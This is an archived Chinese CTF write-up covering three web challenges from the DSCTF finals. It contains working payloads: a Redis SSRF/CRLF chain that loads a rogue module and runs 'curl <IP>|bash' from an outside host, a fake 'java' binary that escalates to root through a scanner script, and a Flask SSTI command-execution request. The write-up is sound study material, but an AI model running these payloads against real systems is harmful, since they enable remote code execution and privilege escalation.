---
title: 强国杯writeup→
author: kveln
blog_name: guokeya.github.io
blog_url: https://guokeya.github.io/
source_url: https://guokeya.github.io/post/HGpbWxgc9
published_at: '2022-08-01'
archived_at: '2027-01-01'
category: 10-ctf-writeups
tags: []
summary: DSCTF 决赛web
license: 版权归原作者所有
content_hash: sha256:cc8abe43717177698f56f9f2bb23b5eecc170d80cfa0fc66baa718b36841964f
---

> **原文标题**：强国杯writeup→
> **作者 / 博客**：kveln（[guokeya.github.io](https://guokeya.github.io/)）
> **原文链接**：<https://guokeya.github.io/post/HGpbWxgc9>
> **发布日期**：2022-08-01 ｜ **归档日期**：2027-01-01
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

# ez_java_new

/actuator/headump
泄露redis密码。

代码逻辑就是注册用户。然后密码放redis。必须登录才能进后续操作

不过除掉登录注册。就一个url路由

![image-20220801130111369](https://c.img.dasctf.com/images/202281/1659330078841-6c05d81a-7587-4106-88d8-cbf6ff4ea90d.png)

本地调。file没用。随便试试gopher。好像输入的都会拼接到HTTP请求里。直接crlf。随便一个协议都行。

![image-20220801130229332](https://c.img.dasctf.com/images/202281/1659330148971-65d83e0a-40d7-444f-b02e-c00e5cd0dba9.png)

然后弹shell就完事了

```
payload=""" HTTP/1.1
auth enw!BKT_hac*pev9nvj
SLAVEOF 1.15.67.142 6379
CONFIG SET dir /tmp/
CONFIG SET dbfilename exp.so
MODULE LOAD /tmp/exp.so
system.exec "curl 1.15.67.142|bash"
1:

"""
for i in payload:
    print(("%"+str(hex(ord(i)))[2:].rjust(2,"0")).replace("%0a","%0d%0a"),end='')
```

# safe_script_new

cookie设置file:///var/www/html/guoke.php

然后1=phpinfo();

发两次包就可以写入文件

然后/scan/run.py。每隔20秒会ps -ef拿到带java的进程。然后readlink到进程指向的exe。并且调用exe -version

```
import subprocess
import re
import os
import time

def get_version(program):
    pid = program[1]
    try:
        exe_path = "/proc/" + pid + "/exe"
        program_path = subprocess.check_output(["su","-l",program[0],"-s",'/bin/bash','-c',f"readlink {exe_path}"], timeout=1).decode('utf-8').strip()
        print(program, "/proc/" + pid + "/exe", program_path)
        return subprocess.check_output([program_path, '--version'], timeout=1).decode('utf-8').strip()
    except Exception as e:
        print(e)
        return None

def get_process_list():
    try:
        process_list = []
        raw = subprocess.check_output(['ps', '-ef']).decode('utf-8').strip()
        # raw = open("a.txt", "r").read()
        lines =  raw.split('\n')
        for line in lines:
            if line.startswith('UID'):
                continue
            data = re.findall(r'^([^\x20]+)\x20+([^\x20]+)\x20+([^\x20]+)\x20+([^\x20]+)\x20+([^\x20]+)\x20+([^\x20]+)\x20+([^\x20]+)\x20+(.+?)$', line)
            if len(data) > 0:
                data = data[0]
            else:
                continue
            print(data, data[-1])
            if "java" in data[-1]:
                process_list.append(data)
        return process_list
    except subprocess.CalledProcessError:
        return None

if __name__ == '__main__':
    while True:
        try:
            processes = get_process_list()
            for process in processes:
                get_version(process)
        except:
            pass
        time.sleep(20)
```

自己编译个二进制叫java。运行

```
#include <stdio.h>
#include <sys/types.h>
#include <unistd.h>
int main(void)
{
setuid(0); setgid(0); system("cat /flag > /tmp/flag&sleep 100");
}
```

然后等着就完事了

# newweb_new

http2加个flask ssti。。。

```
curl --http2-prior-knowledge  'http://39.107.68.43:49774/sup3rh1dep4th/?a=__globals__&b=__getitem__&c=os&d=cat%20/flag' -X POST  -d "data=lipsum[request.args.a][request.args.b](request.args.c).popen(request.args.d).read()";echo
```

下一篇：
[强国杯writeup→](https://guokeya.github.io/post/lhogMO5Iq/)

Copyright ©
[Powered by Gridea](https://github.com/getgridea/gridea)

[▲](#)
